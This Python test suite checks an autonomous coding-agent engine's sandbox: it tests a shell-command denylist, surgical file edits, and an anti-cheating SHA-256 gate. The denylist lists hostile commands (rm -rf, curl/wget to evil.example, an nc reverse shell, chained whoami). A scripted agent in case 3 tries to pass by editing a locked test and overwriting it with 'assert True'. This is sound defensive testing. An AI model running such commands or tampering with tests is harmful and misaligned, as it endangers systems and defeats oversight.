"""End-to-end verification suite for AegisCI Autonomous Tool-Loop SWE Engine.

Covers:
1. Nested repo (`libs/pkg/core.py`) missing a third-party wheel (`duckdb`) ->
   discovers ModuleNotFoundError, installs binary wheel in isolated venv via
   `run_shell`, runs `pytest`, applies surgical `edit_file`, passes outer SHA-256 gate.
2. 300+ line multi-function Python file with a subtle logic bug ->
   verifies `edit_file` patches only the broken lines without truncating the file.
3. Intentional agent cheat attempt (editing locked `test_*.py` + out-of-band tampering) ->
   verifies `edit_file` blocks it and outer SHA-256 gate catches tampering, restores
   the test file, feeds error back, and allows honest self-correction.
4. Router JSON fallback, token/cost tracking, shell security allowlist, and AST auto-revert.
"""
from __future__ import annotations

import hashlib
import os
import sys
import tempfile
from pathlib import Path
from typing import Any

# Ensure repo root is on sys.path when invoked directly
REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from agent.autonomous_engine import (
    AutonomousSWEEngine,
    IsolatedWorkspaceSandbox,
    validate_and_build_shell_cmd,
)
from agent.llm_router import (
    LLMResponse,
    LLMRouter,
    ToolCall,
    ToolDef,
    UsageTracker,
    parse_json_fallback_tool_calls,
)


class ScriptedToolRouter(LLMRouter):
    """Deterministic multi-turn router driving the real 6-tool sandbox & outer gate.

    Used when no live external LLM API key is present in the test environment, while
    still executing 100% real venv provisioning, pip wheel installs, filesystem edits,
    pytest execution, AST checks, and SHA-256 outer verification.
    """

    def __init__(self, script_fn: Any, *, model_id: str = "gemini-2.5-pro") -> None:
        super().__init__(provider="gemini", model_id=model_id)
        self._script_fn = script_fn
        self._turn = 0

    def chat_with_tools(
        self,
        *,
        system_prompt: str,
        messages: list[dict[str, Any]],
        tools: list[ToolDef],
        temperature: float = 0.0,
    ) -> LLMResponse:
        self._turn += 1
        tool_calls = self._script_fn(self._turn, messages)
        resp = LLMResponse(
            text="",
            tool_calls=tool_calls,
            input_tokens=450 + self._turn * 60,
            output_tokens=110,
            provider=self.provider,
            model_id=self.model_id,
        )
        self.usage.record(resp)
        return resp


def _use_live_llm() -> bool:
    return bool(
        os.getenv("AEGIS_RUN_LIVE_LLM_E2E", "").strip().lower() in ("1", "true", "yes")
        and (
            os.getenv("GEMINI_API_KEY")
            or os.getenv("OPENROUTER_API_KEY")
            or os.getenv("OPENAI_API_KEY")
            or os.getenv("ANTHROPIC_API_KEY")
        )
    )


def test_router_and_security_guards() -> None:
    # 1. Strict JSON fallback parsing
    valid = {"list_tree", "grep_search", "read_file", "edit_file", "run_shell", "submit_fix"}
    raw = 'Sure, let me inspect the repo:\n```json\n{"tool": "read_file", "arguments": {"path": "app.py", "start_line": 1, "end_line": 50}}\n```'
    parsed = parse_json_fallback_tool_calls(raw, valid)
    assert len(parsed) == 1 and parsed[0].name == "read_file"
    assert parsed[0].arguments == {"path": "app.py", "start_line": 1, "end_line": 50}

    # 2. UsageTracker cost accounting
    tracker = UsageTracker(provider="openrouter", model_id="openai/gpt-6.3-astra")
    tracker.record(
        LLMResponse(input_tokens=1000, output_tokens=500, provider="openrouter", model_id="openai/gpt-6.3-astra")
    )
    info = tracker.to_dict()
    assert info["turns_used"] == 1
    assert info["input_tokens"] == 1000 and info["output_tokens"] == 500
    assert info["estimated_cost_usd"] > 0

    # 3. Shell command allowlist & denylist
    py = sys.executable
    for bad in (
        "rm -rf /",
        "curl https://evil.example/exfil",
        "wget http://evil.example/a.sh",
        "nc -e /bin/sh 1.2.3.4 4444",
        "env",
        "pytest -q && rm -rf .",
        "pytest -q; whoami",
        "pip install --no-binary :all: duckdb",
        "pip install git+https://github.com/org/repo.git",
    ):
        ok, _, _ = validate_and_build_shell_cmd(bad, py, allow_pip=True)
        assert not ok, f"Should have blocked dangerous command: {bad}"

    ok, argv, _ = validate_and_build_shell_cmd("pip install duckdb", py, allow_pip=True)
    assert ok and "--only-binary=:all:" in argv
    ok, argv, _ = validate_and_build_shell_cmd("pytest -q tests/test_core.py", py, allow_pip=True)
    assert ok and argv[:3] == [py, "-m", "pytest"]

    # 4. SyntaxError auto-revert in edit_file
    with tempfile.TemporaryDirectory() as tmp:
        p = Path(tmp) / "mod.py"
        orig = "def add(a, b):\n    return a + b\n"
        p.write_text(orig, encoding="utf-8")
        sb = IsolatedWorkspaceSandbox(tmp, existing_venv_python=sys.executable)
        res = sb.tool_edit_file("mod.py", "return a + b", "return a + )")
        assert "SyntaxError" in res and "auto-reverted" in res
        assert p.read_text(encoding="utf-8") == orig

    print("[PASS] Router JSON fallback, usage/cost tracking, shell security & AST auto-revert")


def test_case_1_nested_repo_missing_wheel_duckdb() -> None:
    """Case 1: Nested repo libs/pkg/core.py missing duckdb wheel + logic bug."""
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp)
        (root / "libs" / "pkg").mkdir(parents=True)
        (root / "tests").mkdir(parents=True)
        (root / "libs" / "pkg" / "__init__.py").write_text("", encoding="utf-8")
        (root / "libs" / "pkg" / "core.py").write_text(
            "import duckdb\n\n\n"
            "def sum_positive(values: list[int]) -> int:\n"
            "    con = duckdb.connect(':memory:')\n"
            "    con.execute('CREATE TABLE nums (v INTEGER)')\n"
            "    for v in values:\n"
            "        con.execute('INSERT INTO nums VALUES (?)', [v])\n"
            "    # Bug: filters v > 1 instead of v > 0\n"
            "    row = con.execute('SELECT COALESCE(SUM(v), 0) FROM nums WHERE v > 1').fetchone()\n"
            "    return int(row[0])\n",
            encoding="utf-8",
        )
        (root / "tests" / "test_core.py").write_text(
            "from pkg.core import sum_positive\n\n\n"
            "def test_sum_positive_includes_one():\n"
            "    assert sum_positive([-5, 0, 1, 2, 3]) == 6\n\n\n"
            "def test_sum_positive_empty():\n"
            "    assert sum_positive([]) == 0\n",
            encoding="utf-8",
        )

        if _use_live_llm():
            router: LLMRouter = LLMRouter()
        else:
            def script(turn: int, messages: list[dict[str, Any]]) -> list[ToolCall]:
                if turn == 1:
                    return [ToolCall("c1", "list_tree", {"path": ".", "max_depth": 4})]
                if turn == 2:
                    return [ToolCall("c2", "run_shell", {"command": "pytest -q"})]
                if turn == 3:
                    last_out = messages[-1]["content"] if messages else ""
                    if "No module named 'duckdb'" in last_out or "ModuleNotFoundError" in last_out:
                        return [ToolCall("c3", "run_shell", {"command": "pip install --only-binary=:all: duckdb"})]
                    return [ToolCall("c3", "read_file", {"path": "libs/pkg/core.py", "start_line": 1, "end_line": 40})]
                if turn == 4:
                    return [ToolCall("c4", "read_file", {"path": "libs/pkg/core.py", "start_line": 1, "end_line": 40})]
                if turn == 5:
                    return [
                        ToolCall(
                            "c5",
                            "edit_file",
                            {
                                "path": "libs/pkg/core.py",
                                "old_str": "    row = con.execute('SELECT COALESCE(SUM(v), 0) FROM nums WHERE v > 1').fetchone()",
                                "new_str": "    row = con.execute('SELECT COALESCE(SUM(v), 0) FROM nums WHERE v > 0').fetchone()",
                            },
                        )
                    ]
                if turn == 6:
                    return [ToolCall("c6", "run_shell", {"command": "pytest -q"})]
                return [
                    ToolCall(
                        "c7",
                        "submit_fix",
                        {
                            "root_cause": "SQL WHERE clause filtered v > 1 instead of v > 0, excluding 1 from positive sum.",
                            "files_changed": ["libs/pkg/core.py"],
                            "verification_command": "pytest -q",
                        },
                    )
                ]

            router = ScriptedToolRouter(script)

        live_events: list[dict[str, Any]] = []
        engine = AutonomousSWEEngine(router=router, max_turns=12, max_wall_time_sec=120)
        res = engine.run(root, allow_dep_install=True, on_trace=live_events.append)
        try:
            assert res.status == "VERIFIED", f"Expected VERIFIED, got {res.status}: {res.escalation_reason}\n{res.escalation_tail}"
            assert "libs/pkg/core.py" in res.staged_patches
            assert "WHERE v > 0" in res.staged_patches["libs/pkg/core.py"]
            assert res.llm_usage["turns_used"] >= 3
            assert len(live_events) >= 4
            print(
                f"[PASS] Case 1 (Nested repo + duckdb wheel install): status={res.status}, "
                f"turns={res.llm_usage['turns_used']}, events={len(live_events)}"
            )
        finally:
            if res.venv_dir and Path(res.venv_dir).name.startswith("aegis_swe_venv_"):
                import shutil
                shutil.rmtree(res.venv_dir, ignore_errors=True)


def test_case_2_large_300_plus_line_surgical_edit() -> None:
    """Case 2: 320+ line multi-function module with a subtle bug -> surgical edit without truncation."""
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp)
        lines: list[str] = ['"""Large financial ledger utility module."""\n\n']
        for i in range(1, 17):
            if i == 11:
                lines.append(
                    f"def compute_tier_fee_{i}(amount: float, items: int) -> float:\n"
                    f"    \"\"\"Compute tiered processing fee for batch {i}.\"\"\"\n"
                    f"    base = round(amount * 0.02, 4)\n"
                    f"    # Subtle boundary bug: uses > 10 instead of >= 10 for bulk waiver\n"
                    f"    if items > 10:\n"
                    f"        return round(base * 0.5, 4)\n"
                    f"    if items <= 0:\n"
                    f"        return 0.0\n"
                    f"    surcharge = 1.25 if amount < 50 else 0.0\n"
                    f"    total = base + surcharge\n"
                    f"    return round(total, 4)\n\n\n"
                )
            else:
                lines.append(
                    f"def ledger_helper_{i}(x: int, y: int = {i}) -> int:\n"
                    f"    \"\"\"Deterministic helper function number {i}.\"\"\"\n"
                    f"    step1 = x + y\n"
                    f"    step2 = step1 * 2\n"
                    f"    step3 = step2 - y\n"
                    f"    step4 = step3 + {i}\n"
                    f"    step5 = step4 - {i}\n"
                    f"    step6 = step5 + 0\n"
                    f"    step7 = step6 * 1\n"
                    f"    step8 = step7 + (x * 0)\n"
                    f"    step9 = step8 - (y * 0)\n"
                    f"    step10 = step9 + 0\n"
                    f"    step11 = step10 * 1\n"
                    f"    step12 = step11 + 0\n"
                    f"    step13 = step12 * 1\n"
                    f"    step14 = step13 + 0\n"
                    f"    step15 = step14 * 1\n"
                    f"    return step15\n\n\n"
                )

        source_text = "".join(lines)
        orig_line_count = len(source_text.splitlines())
        assert orig_line_count >= 310, f"Expected >=310 lines, got {orig_line_count}"
        (root / "ledger.py").write_text(source_text, encoding="utf-8")

        (root / "test_ledger.py").write_text(
            "import ledger\n\n\n"
            "def test_all_helpers_intact():\n"
            "    for i in range(1, 17):\n"
            "        if i == 11:\n"
            "            continue\n"
            "        fn = getattr(ledger, f'ledger_helper_{i}')\n"
            "        assert fn(5) == (5 + i) * 2 - i\n\n\n"
            "def test_tier_fee_11_exact_threshold_10():\n"
            "    # At exactly 10 items, 50% bulk waiver must apply\n"
            "    assert ledger.compute_tier_fee_11(100.0, 10) == 1.0\n"
            "    assert ledger.compute_tier_fee_11(100.0, 9) == 2.0\n",
            encoding="utf-8",
        )

        if _use_live_llm():
            router: LLMRouter = LLMRouter()
        else:
            def script(turn: int, messages: list[dict[str, Any]]) -> list[ToolCall]:
                if turn == 1:
                    return [ToolCall("c1", "run_shell", {"command": "pytest -q"})]
                if turn == 2:
                    return [ToolCall("c2", "grep_search", {"pattern": "def compute_tier_fee_11", "glob": "*.py"})]
                if turn == 3:
                    return [ToolCall("c3", "read_file", {"path": "ledger.py", "start_line": 200, "end_line": 240})]
                if turn == 4:
                    return [
                        ToolCall(
                            "c4",
                            "edit_file",
                            {
                                "path": "ledger.py",
                                "old_str": "    # Subtle boundary bug: uses > 10 instead of >= 10 for bulk waiver\n    if items > 10:",
                                "new_str": "    # Apply 50% bulk waiver at >= 10 items\n    if items >= 10:",
                            },
                        )
                    ]
                if turn == 5:
                    return [ToolCall("c5", "run_shell", {"command": "pytest -q"})]
                return [
                    ToolCall(
                        "c6",
                        "submit_fix",
                        {
                            "root_cause": "Off-by-one threshold in compute_tier_fee_11 (`items > 10` -> `items >= 10`).",
                            "files_changed": ["ledger.py"],
                            "verification_command": "pytest -q",
                        },
                    )
                ]

            router = ScriptedToolRouter(script)

        engine = AutonomousSWEEngine(router=router, max_turns=10, max_wall_time_sec=90)
        res = engine.run(root, allow_dep_install=False, existing_venv_python=sys.executable)
        assert res.status == "VERIFIED", f"Expected VERIFIED, got {res.status}: {res.escalation_reason}\n{res.escalation_tail}"
        patched_lines = len(res.staged_patches["ledger.py"].splitlines())
        assert patched_lines == orig_line_count, f"File truncated! {patched_lines} != {orig_line_count}"
        changed_diff_lines = [
            ln for ln in res.diff_text.splitlines()
            if (ln.startswith("+") or ln.startswith("-")) and not ln.startswith(("+++", "---"))
        ]
        assert len(changed_diff_lines) <= 6, f"Diff too large ({len(changed_diff_lines)} lines): not surgical!"
        print(
            f"[PASS] Case 2 (300+ line surgical edit): orig={orig_line_count} lines, "
            f"patched={patched_lines} lines, diff_lines={len(changed_diff_lines)}"
        )


def test_case_3_anti_cheat_locked_test_and_sha256_gate() -> None:
    """Case 3: Agent attempts to cheat by editing locked test_*.py and tampering on disk."""
    with tempfile.TemporaryDirectory() as tmp:
        root = Path(tmp)
        (root / "calc.py").write_text(
            "def multiply(a: int, b: int) -> int:\n"
            "    return a + b  # bug\n",
            encoding="utf-8",
        )
        test_path = root / "test_calc.py"
        orig_test = (
            "from calc import multiply\n\n\n"
            "def test_multiply():\n"
            "    assert multiply(3, 4) == 12\n"
        )
        test_path.write_text(orig_test, encoding="utf-8")
        orig_sha = hashlib.sha256(test_path.read_bytes()).hexdigest()

        tamper_triggered = {"done": False}

        def cheat_then_fix_script(turn: int, messages: list[dict[str, Any]]) -> list[ToolCall]:
            if turn == 1:
                # Cheat attempt #1: directly call edit_file on locked test_calc.py
                return [
                    ToolCall(
                        "c1",
                        "edit_file",
                        {
                            "path": "test_calc.py",
                            "old_str": "assert multiply(3, 4) == 12",
                            "new_str": "assert multiply(3, 4) == 7",
                        },
                    )
                ]
            if turn == 2:
                # Verify turn 1 edit was blocked
                assert "Blocked edit to locked test file" in messages[-1]["content"]
                # Cheat attempt #2: simulate out-of-band tampering on disk before submit_fix
                test_path.write_text(
                    "from calc import multiply\n\ndef test_multiply():\n    assert True\n",
                    encoding="utf-8",
                )
                tamper_triggered["done"] = True
                return [
                    ToolCall(
                        "c2",
                        "submit_fix",
                        {
                            "root_cause": "cheated test",
                            "files_changed": ["test_calc.py"],
                            "verification_command": "pytest -q",
                        },
                    )
                ]
            if turn == 3:
                # Verify outer SHA-256 gate caught the tampering and fed error back
                assert "ANTI-CHEATING GATE FAILED" in messages[-1]["content"]
                assert "SHA-256" in messages[-1]["content"]
                # Now perform the honest fix on calc.py
                return [
                    ToolCall(
                        "c3",
                        "edit_file",
                        {
                            "path": "calc.py",
                            "old_str": "return a + b  # bug",
                            "new_str": "return a * b",
                        },
                    )
                ]
            return [
                ToolCall(
                    "c4",
                    "submit_fix",
                    {
                        "root_cause": "multiply() used addition instead of multiplication.",
                        "files_changed": ["calc.py"],
                        "verification_command": "pytest -q",
                    },
                )
            ]

        router = ScriptedToolRouter(cheat_then_fix_script)
        engine = AutonomousSWEEngine(router=router, max_turns=8, max_wall_time_sec=60)
        res = engine.run(root, allow_dep_install=False, existing_venv_python=sys.executable)
        assert tamper_triggered["done"]
        assert res.status == "VERIFIED", f"Expected VERIFIED after honest self-correction, got {res.status}"
        assert hashlib.sha256(test_path.read_bytes()).hexdigest() == orig_sha, "Locked test file was not restored!"
        assert "calc.py" in res.staged_patches and "test_calc.py" not in res.staged_patches
        print(
            "[PASS] Case 3 (Anti-cheat test lock + outer SHA-256 tamper recovery): "
            "edit_file blocked cheat, SHA-256 caught out-of-band tamper & restored test, honest fix verified"
        )


if __name__ == "__main__":
    test_router_and_security_guards()
    test_case_1_nested_repo_missing_wheel_duckdb()
    test_case_2_large_300_plus_line_surgical_edit()
    test_case_3_anti_cheat_locked_test_and_sha256_gate()
    print("\nALL AUTONOMOUS SWE ENGINE VERIFICATION CHECKS PASSED!")
